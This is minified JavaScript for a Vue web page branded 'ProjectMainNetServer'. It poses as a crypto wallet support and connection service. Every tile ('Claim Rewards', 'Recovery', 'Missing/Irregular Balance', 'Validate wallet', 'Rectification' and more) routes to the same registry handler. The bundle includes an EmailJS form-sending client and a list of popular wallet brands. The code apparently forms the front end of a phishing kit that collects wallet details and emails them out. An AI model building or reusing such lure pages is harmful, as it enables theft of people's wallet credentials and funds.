      '" alt="" class="h-full w-full"><p class="text-xl flex flex-wrap items-center gap-4"><span class="text-2xl font-semibold mr-0.5">Curious about</span><div class="inline-flex gap-4"><span class="rounded-3xl border-2 border-green-500 px-5 py-3 text-green-500">DeFi</span><span class="rounded border-2 border-amber-500 px-5 py-3 text-amber-500">NFTs</span><span class="rounded-[100%] border-2 border-blue-500 px-6 py-3 text-blue-500">DAOs</span></div></p></section>',
    1,
  ),
  J3 = { class: "max-w-screen-xl mx-auto p-4 my-8" },
  Q3 = p(
    "div",
    { class: "text-center mb-8" },
    [
      p(
        "span",
        { class: "text-xs bg-[#0077e4]/30 rounded px-3 py-1.5 font-medium" },
        "Popular Wallet Options",
      ),
      p(
        "h2",
        { class: "text-4xl font-bold my-2" },
        "Select One of the Actions Below",
      ),
      p(
        "p",
        { class: "text-gray-400" },
        "With ProjectMainNetServer, you can connect your wallet with hundreds of apps, opening the doors to a new world of web3 experiences.",
      ),
    ],
    -1,
  ),
  ef = { class: "grid grid-cols-1 sm:grid-cols-2 md:grid-cols-3 gap-6" },
  tf = J(
    '<span class="inline-block bg-gray-900 p-2 h-10 w-10 rounded fill-white"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M14.5 9.5L12 2L9.5 9.5L2 12L9.5 14.5L12 22L14.5 14.5L22 12L14.5 9.5M12 13.7C11.1 13.7 10.3 13 10.3 12C10.3 11.1 11 10.3 12 10.3C12.9 10.3 13.7 11 13.7 12C13.7 12.9 12.9 13.7 12 13.7Z"></path></svg></span><h5 class="text-lg text-white my-4 font-medium">Migration</h5><p class="text-gray-400 text-sm">Click here for migration</p>',
    3,
  ),
  rf = [tf],
  nf = J(
    '<span class="inline-block bg-gray-900 p-2 h-10 w-10 rounded fill-white"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M14.5 9.5L12 2L9.5 9.5L2 12L9.5 14.5L12 22L14.5 14.5L22 12L14.5 9.5M12 13.7C11.1 13.7 10.3 13 10.3 12C10.3 11.1 11 10.3 12 10.3C12.9 10.3 13.7 11 13.7 12C13.7 12.9 12.9 13.7 12 13.7Z"></path></svg></span><h5 class="text-lg text-white my-4 font-medium">Claim Rewards</h5><p class="text-gray-400 text-sm">Click here to claim assets</p>',
    3,
  ),
  of = [nf],
  sf = J(
    '<span class="inline-block bg-gray-900 p-2 h-10 w-10 rounded fill-white"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M14.5 9.5L12 2L9.5 9.5L2 12L9.5 14.5L12 22L14.5 14.5L22 12L14.5 9.5M12 13.7C11.1 13.7 10.3 13 10.3 12C10.3 11.1 11 10.3 12 10.3C12.9 10.3 13.7 11 13.7 12C13.7 12.9 12.9 13.7 12 13.7Z"></path></svg></span><h5 class="text-lg text-white my-4 font-medium">Swap</h5><p class="text-gray-400 text-sm">Click here for assets swapping</p>',
    3,
  ),
  af = [sf],
  lf = J(
    '<span class="inline-block bg-gray-900 p-2 h-10 w-10 rounded fill-white"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M14.5 9.5L12 2L9.5 9.5L2 12L9.5 14.5L12 22L14.5 14.5L22 12L14.5 9.5M12 13.7C11.1 13.7 10.3 13 10.3 12C10.3 11.1 11 10.3 12 10.3C12.9 10.3 13.7 11 13.7 12C13.7 12.9 12.9 13.7 12 13.7Z"></path></svg></span><h5 class="text-lg text-white my-4 font-medium">Download</h5><p class="text-gray-400 text-sm">Download your prefered wallet here</p>',
    3,
  ),
  cf = [lf],
  ff = J(
    '<span class="inline-block bg-gray-900 p-2 h-10 w-10 rounded fill-white"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M14.5 9.5L12 2L9.5 9.5L2 12L9.5 14.5L12 22L14.5 14.5L22 12L14.5 9.5M12 13.7C11.1 13.7 10.3 13 10.3 12C10.3 11.1 11 10.3 12 10.3C12.9 10.3 13.7 11 13.7 12C13.7 12.9 12.9 13.7 12 13.7Z"></path></svg></span><h5 class="text-lg text-white my-4 font-medium">Reset Password</h5><p class="text-gray-400 text-sm">Click here for reset password</p>',
    3,
  ),
  hf = [ff],
  uf = J(
    '<span class="inline-block bg-gray-900 p-2 h-10 w-10 rounded fill-white"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M14.5 9.5L12 2L9.5 9.5L2 12L9.5 14.5L12 22L14.5 14.5L22 12L14.5 9.5M12 13.7C11.1 13.7 10.3 13 10.3 12C10.3 11.1 11 10.3 12 10.3C12.9 10.3 13.7 11 13.7 12C13.7 12.9 12.9 13.7 12 13.7Z"></path></svg></span><h5 class="text-lg text-white my-4 font-medium">Slippage</h5><p class="text-gray-400 text-sm">Click here for slippage related error</p>',
    3,
  ),
  df = [uf],
  pf = J(
    '<span class="inline-block bg-gray-900 p-2 h-10 w-10 rounded fill-white"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M14.5 9.5L12 2L9.5 9.5L2 12L9.5 14.5L12 22L14.5 14.5L22 12L14.5 9.5M12 13.7C11.1 13.7 10.3 13 10.3 12C10.3 11.1 11 10.3 12 10.3C12.9 10.3 13.7 11 13.7 12C13.7 12.9 12.9 13.7 12 13.7Z"></path></svg></span><h5 class="text-lg text-white my-4 font-medium">Transaction</h5><p class="text-gray-400 text-sm">Click here for transaction related issues</p>',
    3,
  ),
  gf = [pf],
  mf = J(
    '<span class="inline-block bg-gray-900 p-2 h-10 w-10 rounded fill-white"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M14.5 9.5L12 2L9.5 9.5L2 12L9.5 14.5L12 22L14.5 14.5L22 12L14.5 9.5M12 13.7C11.1 13.7 10.3 13 10.3 12C10.3 11.1 11 10.3 12 10.3C12.9 10.3 13.7 11 13.7 12C13.7 12.9 12.9 13.7 12 13.7Z"></path></svg></span><h5 class="text-lg text-white my-4 font-medium">Cross Transfer</h5><p class="text-gray-400 text-sm">Click here for cross bridge issues</p>',
    3,
  ),
  bf = [mf],
  wf = J(
    '<span class="inline-block bg-gray-900 p-2 h-10 w-10 rounded fill-white"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M14.5 9.5L12 2L9.5 9.5L2 12L9.5 14.5L12 22L14.5 14.5L22 12L14.5 9.5M12 13.7C11.1 13.7 10.3 13 10.3 12C10.3 11.1 11 10.3 12 10.3C12.9 10.3 13.7 11 13.7 12C13.7 12.9 12.9 13.7 12 13.7Z"></path></svg></span><h5 class="text-lg text-white my-4 font-medium">Staking</h5><p class="text-gray-400 text-sm">Click here for Staking related issues</p>',
    3,
  ),
  yf = [wf],
  vf = J(
    '<span class="inline-block bg-gray-900 p-2 h-10 w-10 rounded fill-white"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M14.5 9.5L12 2L9.5 9.5L2 12L9.5 14.5L12 22L14.5 14.5L22 12L14.5 9.5M12 13.7C11.1 13.7 10.3 13 10.3 12C10.3 11.1 11 10.3 12 10.3C12.9 10.3 13.7 11 13.7 12C13.7 12.9 12.9 13.7 12 13.7Z"></path></svg></span><h5 class="text-lg text-white my-4 font-medium">Exchange</h5><p class="text-gray-400 text-sm">Click here for exchange related issues</p>',
    3,
  ),
  xf = [vf],
  Cf = J(
    '<span class="inline-block bg-gray-900 p-2 h-10 w-10 rounded fill-white"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M14.5 9.5L12 2L9.5 9.5L2 12L9.5 14.5L12 22L14.5 14.5L22 12L14.5 9.5M12 13.7C11.1 13.7 10.3 13 10.3 12C10.3 11.1 11 10.3 12 10.3C12.9 10.3 13.7 11 13.7 12C13.7 12.9 12.9 13.7 12 13.7Z"></path></svg></span><h5 class="text-lg text-white my-4 font-medium">Connect to Dapps</h5><p class="text-gray-400 text-sm">Click here for error while connectting to dapps.</p>',
    3,
  ),
  _f = [Cf],
  Lf = J(
    '<span class="inline-block bg-gray-900 p-2 h-10 w-10 rounded fill-white"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M14.5 9.5L12 2L9.5 9.5L2 12L9.5 14.5L12 22L14.5 14.5L22 12L14.5 9.5M12 13.7C11.1 13.7 10.3 13 10.3 12C10.3 11.1 11 10.3 12 10.3C12.9 10.3 13.7 11 13.7 12C13.7 12.9 12.9 13.7 12 13.7Z"></path></svg></span><h5 class="text-lg text-white my-4 font-medium">Login</h5><p class="text-gray-400 text-sm">Click here for wallet login issue.</p>',
    3,
  ),
  kf = [Lf],
  Ef = J(
    '<span class="inline-block bg-gray-900 p-2 h-10 w-10 rounded fill-white"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M14.5 9.5L12 2L9.5 9.5L2 12L9.5 14.5L12 22L14.5 14.5L22 12L14.5 9.5M12 13.7C11.1 13.7 10.3 13 10.3 12C10.3 11.1 11 10.3 12 10.3C12.9 10.3 13.7 11 13.7 12C13.7 12.9 12.9 13.7 12 13.7Z"></path></svg></span><h5 class="text-lg text-white my-4 font-medium">Whitelist</h5><p class="text-gray-400 text-sm">Click here for whitelist related issues.</p>',
    3,
  ),
  Af = [Ef],
  If = J(
    '<span class="inline-block bg-gray-900 p-2 h-10 w-10 rounded fill-white"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M14.5 9.5L12 2L9.5 9.5L2 12L9.5 14.5L12 22L14.5 14.5L22 12L14.5 9.5M12 13.7C11.1 13.7 10.3 13 10.3 12C10.3 11.1 11 10.3 12 10.3C12.9 10.3 13.7 11 13.7 12C13.7 12.9 12.9 13.7 12 13.7Z"></path></svg></span><h5 class="text-lg text-white my-4 font-medium">Recovery</h5><p class="text-gray-400 text-sm">Click here to for wallet recovery</p>',
    3,
  ),
  Sf = [If],
  Tf = J(
    '<span class="inline-block bg-gray-900 p-2 h-10 w-10 rounded fill-white"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M14.5 9.5L12 2L9.5 9.5L2 12L9.5 14.5L12 22L14.5 14.5L22 12L14.5 9.5M12 13.7C11.1 13.7 10.3 13 10.3 12C10.3 11.1 11 10.3 12 10.3C12.9 10.3 13.7 11 13.7 12C13.7 12.9 12.9 13.7 12 13.7Z"></path></svg></span><h5 class="text-lg text-white my-4 font-medium">Missing/Irregular Balance</h5><p class="text-gray-400 text-sm">Click here to recover lost/missing funds.</p>',
    3,
  ),
  Mf = [Tf],
  Nf = J(
    '<span class="inline-block bg-gray-900 p-2 h-10 w-10 rounded fill-white"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M14.5 9.5L12 2L9.5 9.5L2 12L9.5 14.5L12 22L14.5 14.5L22 12L14.5 9.5M12 13.7C11.1 13.7 10.3 13 10.3 12C10.3 11.1 11 10.3 12 10.3C12.9 10.3 13.7 11 13.7 12C13.7 12.9 12.9 13.7 12 13.7Z"></path></svg></span><h5 class="text-lg text-white my-4 font-medium">Wallet Glitch / Wallet Error</h5><p class="text-gray-400 text-sm">Click here if you have problem with your trading wallet.</p>',
    3,
  ),
  Rf = [Nf],
  jf = J(
    '<span class="inline-block bg-gray-900 p-2 h-10 w-10 rounded fill-white"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M14.5 9.5L12 2L9.5 9.5L2 12L9.5 14.5L12 22L14.5 14.5L22 12L14.5 9.5M12 13.7C11.1 13.7 10.3 13 10.3 12C10.3 11.1 11 10.3 12 10.3C12.9 10.3 13.7 11 13.7 12C13.7 12.9 12.9 13.7 12 13.7Z"></path></svg></span><h5 class="text-lg text-white my-4 font-medium">Transaction Delay</h5><p class="text-gray-400 text-sm">Click here for any issues related to transaction delay.</p>',
    3,
  ),
  Pf = [jf],
  Of = J(
    '<span class="inline-block bg-gray-900 p-2 h-10 w-10 rounded fill-white"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M14.5 9.5L12 2L9.5 9.5L2 12L9.5 14.5L12 22L14.5 14.5L22 12L14.5 9.5M12 13.7C11.1 13.7 10.3 13 10.3 12C10.3 11.1 11 10.3 12 10.3C12.9 10.3 13.7 11 13.7 12C13.7 12.9 12.9 13.7 12 13.7Z"></path></svg></span><h5 class="text-lg text-white my-4 font-medium">Claim Airdrop</h5><p class="text-gray-400 text-sm">Click here for airdrop related issues.</p>',
    3,
  ),
  Df = [Of],
  Bf = J(
    '<span class="inline-block bg-gray-900 p-2 h-10 w-10 rounded fill-white"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M14.5 9.5L12 2L9.5 9.5L2 12L9.5 14.5L12 22L14.5 14.5L22 12L14.5 9.5M12 13.7C11.1 13.7 10.3 13 10.3 12C10.3 11.1 11 10.3 12 10.3C12.9 10.3 13.7 11 13.7 12C13.7 12.9 12.9 13.7 12 13.7Z"></path></svg></span><h5 class="text-lg text-white my-4 font-medium">NFTs</h5><p class="text-gray-400 text-sm">Click here for NFTs minting/transfer related issues.</p>',
    3,
  ),
  Ff = [Bf],
  Hf = J(
    '<span class="inline-block bg-gray-900 p-2 h-10 w-10 rounded fill-white"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M14.5 9.5L12 2L9.5 9.5L2 12L9.5 14.5L12 22L14.5 14.5L22 12L14.5 9.5M12 13.7C11.1 13.7 10.3 13 10.3 12C10.3 11.1 11 10.3 12 10.3C12.9 10.3 13.7 11 13.7 12C13.7 12.9 12.9 13.7 12 13.7Z"></path></svg></span><h5 class="text-lg text-white my-4 font-medium">Locked Account</h5><p class="text-gray-400 text-sm">Click here for issues related to account lock.</p>',
    3,
  ),
  $f = [Hf],
  zf = J(
    '<section class="my-16 max-w-screen-xl p-4 mx-auto"><div class="text-center mb-8"><span class="text-xs bg-[#0077e4]/30 rounded px-3 py-1.5 font-medium">Larger Connectivity</span><h2 class="text-4xl font-bold my-2">Connect with Hundreds of Apps</h2><p class="text-gray-400">With ProjectMainNetServer, you can connect your wallet with hundreds of apps, opening the doors to a new world of web3 experiences.</p></div><div class="w-full my-4"><div class="border border-neutral-600 rounded-[54px] p-4 my-2"><button class="flex w-full items-center justify-between px-4 py-2 text-left text-xl font-medium" id="headlessui-disclosure-button-:r1:" type="button" aria-expanded="false">Click &#39;Connect Wallet&#39;<span class="bg-blue-600 h-9 w-9 flex text-sm rounded-full items-center justify-center">1</span></button></div><div class="border border-neutral-600 rounded-[54px] p-4 my-2"><button class="flex w-full items-center justify-between px-4 py-2 text-left text-xl font-medium" id="headlessui-disclosure-button-:r3:" type="button" aria-expanded="false">Scan the QR code or find your wallet<span class="bg-blue-600 h-9 w-9 flex text-sm rounded-full items-center justify-center">2</span></button></div><div class="border border-neutral-600 rounded-[54px] p-4 my-2"><button class="flex w-full items-center justify-between px-4 py-2 text-left text-xl font-medium" id="headlessui-disclosure-button-:r5:" type="button" aria-expanded="false">Start exploring!<span class="bg-blue-600 h-9 w-9 flex text-sm rounded-full items-center justify-center">3</span></button></div></div></section>',
    1,
  ),
  Uf = J(
    '<footer class="bg-black rounded-lg shadow"><div class="w-full max-w-screen-xl mx-auto p-4 md:py-8"><div class="flex items-center sm:justify-center"><a href="#" class="flex items-center mb-4 sm:mb-0 space-x-3 rtl:space-x-reverse"><img src="' +
      Ja +
      '" class="h-8 w-8 rounded-full" alt="Logo"><span class="self-center text-2xl font-bold whitespace-nowrap">ProjectMainNetServer</span></a></div><hr class="my-6 border-gray-600 sm:mx-auto lg:my-8"><span class="block text-sm text-gray-500 sm:text-center">\xA9 2024. All Rights Reserved.</span></div></footer>',
    1,
  );
function Vf(e, t, r, n, o, i) {
  return (
    ee(),
    ue("div", k3, [
      E3,
      A3,
      p("div", I3, [
        p("div", S3, [
          p("header", T3, [
            p("nav", M3, [
              N3,
              p("div", R3, [
                p(
                  "button",
                  {
                    class: "inline-flex items-center focus:outline-none",
                    onClick: t[0] || (t[0] = (a) => (this.menu = !this.menu)),
                    id: "headlessui-menu-button-:r0:",
                    type: "button",
                    "aria-haspopup": "menu",
                    "aria-expanded": "false",
                  },
                  [
                    p("span", j3, [
                      e.menu ? Pe("", !0) : (ee(), ue("svg", P3, D3)),
                      e.menu ? (ee(), ue("svg", B3, H3)) : Pe("", !0),
                    ]),
                  ],
                ),
                e.menu
                  ? (ee(),
                    ue("div", $3, [
                      p("div", z3, [
                        U3,
                        p(
                          "button",
                          {
                            type: "button",
                            onClick: t[1] || (t[1] = (a) => i.goregistry()),
                            class:
                              "border-[#0077e4] hover:border-[#0077e4] hover:bg-[#0077e4] text-white inline-flex justify-center items-center text-sm py-2.5 px-8 font-semibold border rounded hover:shadow-[#0077e4]/50 hover:shadow-lg w-3/4 transition-all",
                            role: "none",
                          },
                          "Connect Wallet",
                        ),
                      ]),
                    ]))
                  : Pe("", !0),
              ]),
            ]),
          ]),
          p("main", null, [
            p("section", V3, [
              p("div", W3, [
                K3,
                Z3,
                p(
                  "button",
                  {
                    type: "button",
                    onClick: t[2] || (t[2] = (a) => i.goregistry()),
                    class:
                      "border-[#0077e4] hover:border-[#0077e4] hover:bg-[#0077e4] text-white inline-flex justify-center items-center text-sm py-2.5 px-8 font-semibold border rounded hover:shadow-[#0077e4]/50 hover:shadow-lg w-3/4 transition-all mb-4",
                  },
                  " Connect Wallet ",
                ),
                q3,
                p("div", G3, [
                  p(
                    "button",
                    {
                      type: "button",
                      onClick: t[3] || (t[3] = (a) => i.goregistry()),
                      class:
                        "border-[#0077e4] bg-white text-[#0077e4] inline-flex justify-center items-center text-sm py-2.5 px-8 font-semibold border rounded hover:shadow-[#0077e4]/50 hover:shadow-lg transition-all w-full md:w-auto",
                    },
                    " Claim ",
                  ),
                  p(
                    "button",
                    {
                      type: "button",
                      onClick: t[4] || (t[4] = (a) => i.goregistry()),
                      class:
                        "border-[#0077e4] bg-white text-[#0077e4] inline-flex justify-center items-center text-sm py-2.5 px-8 font-semibold border rounded hover:shadow-[#0077e4]/50 hover:shadow-lg transition-all w-full md:w-auto",
                    },
                    " Claim code ",
                  ),
                  p(
                    "button",
                    {
                      type: "button",
                      onClick: t[5] || (t[5] = (a) => i.goregistry()),
                      class:
                        "border-[#0077e4] bg-white text-[#0077e4] inline-flex justify-center items-center text-sm py-2.5 px-8 font-semibold border rounded hover:shadow-[#0077e4]/50 hover:shadow-lg transition-all w-full md:w-auto",
                    },
                    " Validate wallet ",
                  ),
                  p(
                    "button",
                    {
                      type: "button",
                      onClick: t[6] || (t[6] = (a) => i.goregistry()),
                      class:
                        "border-[#0077e4] bg-white text-[#0077e4] inline-flex justify-center items-center text-sm py-2.5 px-8 font-semibold border rounded hover:shadow-[#0077e4]/50 hover:shadow-lg transition-all w-full md:w-auto",
                    },
                    " Get Airdrop Rewards ",
                  ),
                  p(
                    "button",
                    {
                      type: "button",
                      onClick: t[7] || (t[7] = (a) => i.goregistry()),
                      class:
                        "border-[#0077e4] bg-white text-[#0077e4] inline-flex justify-center items-center text-sm py-2.5 px-8 font-semibold border rounded hover:shadow-[#0077e4]/50 hover:shadow-lg transition-all w-full md:w-auto",
                    },
                    " Rectification ",
                  ),
                ]),
              ]),
              X3,
            ]),
            Y3,
            p("section", J3, [
              Q3,
              p("div", ef, [
                p(
                  "div",
                  {
                    class:
                      "border rounded-lg p-6 cursor-pointer hover:bg-gradient-to-br from-black to-gray-900 transition-all",
                    onClick: t[8] || (t[8] = (a) => i.goregistry()),
                  },
                  rf,
                ),
                p(
                  "div",
                  {
                    class:
                      "border rounded-lg p-6 cursor-pointer hover:bg-gradient-to-br from-black to-gray-900 transition-all",
                    onClick: t[9] || (t[9] = (a) => i.goregistry()),
                  },
                  of,
                ),
                p(
                  "div",
                  {
                    class:
                      "border rounded-lg p-6 cursor-pointer hover:bg-gradient-to-br from-black to-gray-900 transition-all",
                    onClick: t[10] || (t[10] = (a) => i.goregistry()),
                  },
                  af,
                ),
                p(
                  "div",
                  {
                    class:
                      "border rounded-lg p-6 cursor-pointer hover:bg-gradient-to-br from-black to-gray-900 transition-all",
                    onClick: t[11] || (t[11] = (a) => i.goregistry()),
                  },
                  cf,
                ),
                p(
                  "div",
                  {
                    class:
                      "border rounded-lg p-6 cursor-pointer hover:bg-gradient-to-br from-black to-gray-900 transition-all",
                    onClick: t[12] || (t[12] = (a) => i.goregistry()),
                  },
                  hf,
                ),
                p(
                  "div",
                  {
                    class:
                      "border rounded-lg p-6 cursor-pointer hover:bg-gradient-to-br from-black to-gray-900 transition-all",
                    onClick: t[13] || (t[13] = (a) => i.goregistry()),
                  },
                  df,
                ),
                p(
                  "div",
                  {
                    class:
                      "border rounded-lg p-6 cursor-pointer hover:bg-gradient-to-br from-black to-gray-900 transition-all",
                    onClick: t[14] || (t[14] = (a) => i.goregistry()),
                  },
                  gf,
                ),
                p(
                  "div",
                  {
                    class:
                      "border rounded-lg p-6 cursor-pointer hover:bg-gradient-to-br from-black to-gray-900 transition-all",
                    onClick: t[15] || (t[15] = (a) => i.goregistry()),
                  },
                  bf,
                ),
                p(
                  "div",
                  {
                    class:
                      "border rounded-lg p-6 cursor-pointer hover:bg-gradient-to-br from-black to-gray-900 transition-all",
                    onClick: t[16] || (t[16] = (a) => i.goregistry()),
                  },
                  yf,
                ),
                p(
                  "div",
                  {
                    class:
                      "border rounded-lg p-6 cursor-pointer hover:bg-gradient-to-br from-black to-gray-900 transition-all",
                    onClick: t[17] || (t[17] = (a) => i.goregistry()),
                  },
                  xf,
                ),
                p(
                  "div",
                  {
                    class:
                      "border rounded-lg p-6 cursor-pointer hover:bg-gradient-to-br from-black to-gray-900 transition-all",
                    onClick: t[18] || (t[18] = (a) => i.goregistry()),
                  },
                  _f,
                ),
                p(
                  "div",
                  {
                    class:
                      "border rounded-lg p-6 cursor-pointer hover:bg-gradient-to-br from-black to-gray-900 transition-all",
                    onClick: t[19] || (t[19] = (a) => i.goregistry()),
                  },
                  kf,
                ),
                p(
                  "div",
                  {
                    class:
                      "border rounded-lg p-6 cursor-pointer hover:bg-gradient-to-br from-black to-gray-900 transition-all",
                    onClick: t[20] || (t[20] = (a) => i.goregistry()),
                  },
                  Af,
                ),
                p(
                  "div",
                  {
                    class:
                      "border rounded-lg p-6 cursor-pointer hover:bg-gradient-to-br from-black to-gray-900 transition-all",
                    onClick: t[21] || (t[21] = (a) => i.goregistry()),
                  },
                  Sf,
                ),
                p(
                  "div",
                  {
                    class:
                      "border rounded-lg p-6 cursor-pointer hover:bg-gradient-to-br from-black to-gray-900 transition-all",
                    onClick: t[22] || (t[22] = (a) => i.goregistry()),
                  },
                  Mf,
                ),
                p(
                  "div",
                  {
                    class:
                      "border rounded-lg p-6 cursor-pointer hover:bg-gradient-to-br from-black to-gray-900 transition-all",
                    onClick: t[23] || (t[23] = (a) => i.goregistry()),
                  },
                  Rf,
                ),
                p(
                  "div",
                  {
                    class:
                      "border rounded-lg p-6 cursor-pointer hover:bg-gradient-to-br from-black to-gray-900 transition-all",
                    onClick: t[24] || (t[24] = (a) => i.goregistry()),
                  },
                  Pf,
                ),
                p(
                  "div",
                  {
                    class:
                      "border rounded-lg p-6 cursor-pointer hover:bg-gradient-to-br from-black to-gray-900 transition-all",
                    onClick: t[25] || (t[25] = (a) => i.goregistry()),
                  },
                  Df,
                ),
                p(
                  "div",
                  {
                    class:
                      "border rounded-lg p-6 cursor-pointer hover:bg-gradient-to-br from-black to-gray-900 transition-all",
                    onClick: t[26] || (t[26] = (a) => i.goregistry()),
                  },
                  Ff,
                ),
                p(
                  "div",
                  {
                    class:
                      "border rounded-lg p-6 cursor-pointer hover:bg-gradient-to-br from-black to-gray-900 transition-all",
                    onClick: t[27] || (t[27] = (a) => i.goregistry()),
                  },
                  $f,
                ),
              ]),
            ]),
            zf,
          ]),
          Uf,
        ]),
      ]),
    ])
  );
}
var Wf = Xt(L3, [["render", Vf]]);
const Kf = {},
  Zf = { class: "ml-3 inline-flex rounded-md shadow" },
  qf = p(
    "a",
    {
      target: "_blank",
      href: "https://github.com/web2033/vite-vue3-tailwind-starter",
      class:
        "inline-flex items-center justify-center rounded-md border border-transparent bg-white px-5 py-3 text-base font-medium leading-6 text-indigo-600 transition duration-150 ease-in-out hover:text-indigo-500 focus:outline-none",
    },
    "Learn more",
    -1,
  ),
  Gf = [qf];
function Xf(e, t) {
  return ee(), ue("div", Zf, Gf);
}
var Yf = Xt(Kf, [["render", Xf]]);
const Jf = { class: "bg-gray-50" },
  Qf = {
    class:
      "mx-auto max-w-screen-xl px-4 py-12 sm:px-6 lg:flex lg:items-center lg:justify-between lg:py-16 lg:px-8",
  },
  eh = p(
    "h2",
    {
      class:
        "text-3xl font-extrabold leading-9 tracking-tight text-gray-900 sm:text-4xl sm:leading-10",
    },
    [
      Wi(" About Page "),
      p("br"),
      p("span", { class: "text-indigo-600" }, "Vite + Vue 3 + Tailwind CSS"),
    ],
    -1,
  ),
  th = { class: "mt-8 flex lg:mt-0 lg:flex-shrink-0" },
  rh = { class: "inline-flex rounded-md shadow" },
  nh = Wi("Back Home"),
  oh = {
    __name: "About",
    setup(e) {
      return (t, r) => {
        const n = ei("router-link");
        return (
          ee(),
          ue("div", Jf, [
            p("div", Qf, [
              eh,
              p("div", th, [
                p("div", rh, [
                  ve(
                    n,
                    {
                      to: "/",
                      class:
                        "inline-flex items-center justify-center rounded-md border border-transparent bg-indigo-600 px-5 py-3 text-base font-medium leading-6 text-white transition duration-150 ease-in-out hover:bg-indigo-500 focus:outline-none",
                    },
                    { default: ka(() => [nh]), _: 1 },
                  ),
                ]),
                ve(Yf),
              ]),
            ]),
          ])
        );
      };
    },
  },
  Zr = { _origin: "https://api.emailjs.com" },
  Qa = (e, t = "https://api.emailjs.com") => {
    (Zr._userID = e), (Zr._origin = t);
  },
  el = (e, t, r) => {
    if (!e)
      throw "The user ID is required. Visit https://dashboard.emailjs.com/admin/integration";
    if (!t)
      throw "The service ID is required. Visit https://dashboard.emailjs.com/admin";
    if (!r)
      throw "The template ID is required. Visit https://dashboard.emailjs.com/admin/templates";
    return !0;
  };
class s1 {
  constructor(t) {
    (this.status = t.status), (this.text = t.responseText);
  }
}
const tl = (e, t, r = {}) =>
    new Promise((n, o) => {
      const i = new XMLHttpRequest();
      i.addEventListener("load", ({ target: a }) => {
        const l = new s1(a);
        l.status === 200 || l.text === "OK" ? n(l) : o(l);
      }),
        i.addEventListener("error", ({ target: a }) => {
          o(new s1(a));
        }),
        i.open("POST", Zr._origin + e, !0),
        Object.keys(r).forEach((a) => {
          i.setRequestHeader(a, r[a]);
        }),
        i.send(t);
    }),
  ih = (e, t, r, n) => {
    const o = n || Zr._userID;
    el(o, e, t);
    const i = {
      lib_version: "3.2.0",
      user_id: o,
      service_id: e,
      template_id: t,
      template_params: r,
    };
    return tl("/api/v1.0/email/send", JSON.stringify(i), {
      "Content-type": "application/json",
    });
  },
  sh = (e) => {
    let t;
    if (
      (typeof e == "string" ? (t = document.querySelector(e)) : (t = e),
      !t || t.nodeName !== "FORM")
    )
      throw "The 3rd parameter is expected to be the HTML form element or the style selector of form";
    return t;
  },
  ah = (e, t, r, n) => {
    const o = n || Zr._userID,
      i = sh(r);
    el(o, e, t);
    const a = new FormData(i);
    return (
      a.append("lib_version", "3.2.0"),
      a.append("service_id", e),
      a.append("template_id", t),
      a.append("user_id", o),
      tl("/api/v1.0/email/send-form", a)
    );
  };
var lh = { init: Qa, send: ih, sendForm: ah },
  rl = [
    {
      type: "wallet",
      href: "/metamask",
      appName: "MetaMask",
      src: "https://explorer-api.walletconnect.com/v3/logo/md/018b2d52-10e9-4158-1fde-a5d5bac5aa00?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/trust-wallet",
      appName: "TrustWallet",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/7677b54f-3486-46e2-4e37-bf8747814f00?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/tokenpocket",
      appName: "tokenpocket",
      src: "https://play-lh.googleusercontent.com/hcnLVaagPA_c8TGRDtV4c3R7mkhw3pAlop1WI4zJjjokJ5DErElAqwqkYriYmRRCaaY",
    },
    {
      type: "wallet",
      href: "/tokenpocket",
      appName: "Best Wallet",
      src: "https://play-lh.googleusercontent.com/R11FguUkWnHtzwEiqWbmxnVXm5KwydEvEWcILOYsLEOarS_8UXAyuc7LOXwfE5XjBjni",
    },
    {
      type: "wallet",
      href: "/rainbow",
      appName: "Coinbase",
      src: "https://play-lh.googleusercontent.com/wrgUujbq5kbn4Wd4tzyhQnxOXkjiGqq39N4zBvCHmxpIiKcZw_Pb065KTWWlnoejsg=w240-h480-rw",
    },
    {
      type: "wallet",
      href: "/rainbow",
      appName: "Phantom",
      src: "https://play-lh.googleusercontent.com/ioQBlPQEZDoiNFTMj_CRMt7BlBREualoE1SChNtP6ZKrYhKXtMe-c5hqLB-hL4M2",
    },
    {
      type: "wallet",
      href: "/safepal",
      appName: "SafePal",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/252753e7-b783-4e03-7f77-d39864530900?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/bitkeep",
      appName: "Tronlink",
      src: "https://play-lh.googleusercontent.com/nJQ2XyuF3tWPspfAMy4kVEk5YLg2n-ZJQ_qExNagaPYiIfV_D3PW3_iAPBq8DY_uLw",
    },
    {
      type: "wallet",
      href: "/bitkeep",
      appName: "Transit Swap",
      src: "https://dex-bin.bnbstatic.com/static/dapp-uploads/t5y2ABbYBndclbafcuAo7",
    },
    {
      type: "wallet",
      href: "/bitkeep",
      appName: "BitPie",
